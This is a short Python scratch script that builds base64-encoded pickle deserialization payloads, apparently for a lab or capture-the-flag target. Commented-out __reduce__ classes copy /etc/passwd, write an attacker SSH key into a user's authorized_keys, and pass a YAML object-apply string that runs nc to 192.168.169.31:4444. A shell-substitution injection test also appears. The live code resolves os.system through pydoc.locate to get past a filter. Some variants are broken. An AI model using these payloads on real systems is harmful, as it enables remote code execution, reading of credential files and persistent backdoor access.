import base64
import pickle
#import os
#import subprocess
#from pathlib import Path
#import shutil

#Path("/tmp/mydir").mkdir(parents=True, exist_ok=True)

"""
class Malicious:
    def __reduce__(self):
        return (os.system, ('cp /etc/passwd /tmp/hello',))  

class Malicious:
    def __reduce__(self):
        return (subprocess.Popen, (['cat', '/etc/passwd', '/tmp/hello'],))

class Malicious:
    def __reduce__(self):
        return (Path.write_text, (Path("/home/vanessa/.ssh/authorized_keys"), "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIMzQ0e5rqRTC6tUelSOGIKo0xdxkevp7EbOc6oBEVUa2 eddsa-key-20260731"))
        
class Malicious:
    def __reduce__(self):
        return (shutil, ("/home/norm/authorized_keys", "/home/vanessa/.ssh/authorized_keys"))


class Malicious:
    def __reduce__(self):
        return (Path.write_text, (Path("/home/vanessa/.ssh/authorized_keys"), "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIMzQ0e5rqRTC6tUelSOGIKo0xdxkevp7EbOc6oBEVUa2 eddsa-key-20260731"))
payload = pickle.dumps('"$(touch /tmp/iamworking.txt)')
encoded_data = base64.b64encode(payload).decode()


pyyaml didnt work
s= '!!python/object/apply:os.system ["nc 192.168.169.31 4444"]'
payload2 = pickle.dumps(s)
encoded_data2 = base64.b64encode(payload2).decode()
print(encoded_data2)
"""




import pydoc

class Test:
    def __reduce__(self):
        return (pydoc.locate, ("os.system",))
        
        
        
payload = pickle.dumps(Test())
encoded_data = base64.b64encode(payload).decode()
print(encoded_data)

